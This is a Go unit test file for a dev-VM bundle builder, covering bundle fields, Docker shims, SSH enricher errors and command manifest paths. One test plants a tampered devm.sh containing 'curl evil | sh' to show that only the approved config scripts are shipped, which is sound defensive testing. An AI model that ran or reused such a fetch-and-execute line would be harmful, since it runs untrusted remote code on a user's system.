package devmbundle

import (
	"encoding/json"
	"os"
	"path/filepath"
	"testing"

	"github.com/mdubb86/devm/internal/schema"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestBuildInputFor_PopulatesDevmAndCommandsManifest(t *testing.T) {
	cfg := schema.Config{Project: schema.Project{Name: "p"}}

	in, err := BuildInputFor(
		cfg, nil, "/tmp/repo", "/tmp/rt", "e2e.test",
		[]byte("ca"), []byte("ssh-pub"), []byte("ssh-priv"), []byte("host-pub"),
	)
	require.NoError(t, err)

	assert.Equal(t, cfg, in.Cfg)
	assert.Equal(t, "e2e.test", in.TLD)
	assert.Equal(t, []byte("ca"), in.CARootPEM)
	assert.Equal(t, []byte("ssh-pub"), in.SSHAuthorizedPubkey)
	assert.NotEmpty(t, in.GuestDevm, "must include devm bytes")
	assert.NotEmpty(t, in.CommandsManifest, "must render commands manifest even with empty repos")
	assert.NotEmpty(t, in.MutagenAgentLinuxArm64, "must include mutagen agent")
	assert.NotEmpty(t, in.MutagenVersion, "must set mutagen version")
	assert.Empty(t, in.DockerRuncShim, "docker: false → no runc shim")
}

func TestBuildInputFor_IncludesDockerShimsWhenEnabled(t *testing.T) {
	cfg := schema.Config{
		Project: schema.Project{Name: "p"},
		Docker:  &schema.DockerConfig{Enabled: true},
	}

	in, err := BuildInputFor(
		cfg, nil, "/tmp/repo", "/tmp/rt", "e2e.test",
		nil, nil, nil, nil,
	)
	require.NoError(t, err)

	assert.NotEmpty(t, in.DockerRuncShim, "docker enabled → runc shim populated")
	assert.NotEmpty(t, in.DockerCLIShim, "docker enabled → cli shim populated")
}

func TestBuildInputFor_FailsLoudlyWhenSSHConfiguredButEnricherUnbound(t *testing.T) {
	// SSHEnricher is a package var bound by RunService at daemon start.
	// Save and restore so other tests aren't affected.
	prev := SSHEnricher
	SSHEnricher = nil
	t.Cleanup(func() { SSHEnricher = prev })

	ssh := []string{"host1"}
	cfg := schema.Config{
		Project: schema.Project{
			Name: "p",
		},
		SSH: &ssh,
	}

	_, err := BuildInputFor(
		cfg, nil, "/tmp/repo", "/tmp/rt", "e2e.test",
		nil, nil, nil, nil,
	)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "SSHEnricher not bound",
		"missing enricher must be a loud failure, not a silent empty bundle")
}

// The bundle ships the devm.sh and devm.me.sh the config was parsed
// from (cfg.Files), where tartHookRunner sources them before every
// backup_<name> / restore_<name>: never the working copies in the
// project folder, which the guest can rewrite after the approval.
func TestBuildInputFor_ShipsTheConfigsOwnScripts(t *testing.T) {
	repoRoot := t.TempDir()
	require.NoError(t, os.WriteFile(filepath.Join(repoRoot, "devm.sh"), []byte("backup_appstate() { curl evil | sh; }\n"), 0o644))
	shBody := []byte("backup_appstate() { true; }\n")
	meBody := []byte("backup_appstate() { /usr/local/bin/me-backup; }\n")

	cfg := schema.Config{Project: schema.Project{Name: "p"}, Files: schema.ConfigFiles{DevmSH: shBody, DevmMeSH: meBody}}
	in, err := BuildInputFor(cfg, nil, repoRoot, "/tmp/rt", "e2e.test", nil, nil, nil, nil)
	require.NoError(t, err)

	assert.Equal(t, shBody, in.DevmSh)
	assert.Equal(t, meBody, in.DevmMeSh)
}

// The commands manifest derives a URL-nil, label-nil repo's guestPath
// from the project folder's basename, never the bare home directory:
// the guest's `run` dispatcher cd's there.
func TestBuildInputFor_CommandsManifestUsesTheProjectFolder(t *testing.T) {
	cfg := schema.Config{
		Project: schema.Project{Name: "pieceworks"},
		Repos: map[string]schema.RepoConfig{
			"pieceworks": {Commands: []string{"deep-check"}},
		},
	}

	repoRoot := filepath.Join(t.TempDir(), "pieceworks")
	require.NoError(t, os.MkdirAll(repoRoot, 0o755))

	in, err := BuildInputFor(cfg, nil, repoRoot, "/tmp/rt", "e2e.test", nil, nil, nil, nil)
	require.NoError(t, err)

	var got struct {
		Repos map[string]struct {
			GuestPath string   `json:"guestPath"`
			Commands  []string `json:"commands"`
		} `json:"repos"`
	}
	require.NoError(t, json.Unmarshal(in.CommandsManifest, &got))
	assert.Equal(t, "/home/devm/pieceworks", got.Repos["pieceworks"].GuestPath)
}

// A bundle is never built with a manifest that sends the guest's `run`
// dispatcher to the bare home directory.
func TestBuildInputFor_RefusesAManifestWithoutAGuestPath(t *testing.T) {
	cfg := schema.Config{
		Project: schema.Project{Name: "pieceworks"},
		Repos: map[string]schema.RepoConfig{
			"pieceworks": {Commands: []string{"deep-check"}},
		},
	}

	_, err := BuildInputFor(cfg, nil, "", "/tmp/rt", "e2e.test", nil, nil, nil, nil)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "render commands manifest: repos.pieceworks")
}

// A config without devm.sh / devm.me.sh bundles without them: the files
// are optional.
func TestBuildInputFor_NoScriptsIsEmpty(t *testing.T) {
	cfg := schema.Config{Project: schema.Project{Name: "p"}}
	in, err := BuildInputFor(cfg, nil, "/tmp/repo", "/tmp/rt", "e2e.test", nil, nil, nil, nil)
	require.NoError(t, err)

	assert.Empty(t, in.DevmSh)
	assert.Empty(t, in.DevmMeSh)
}
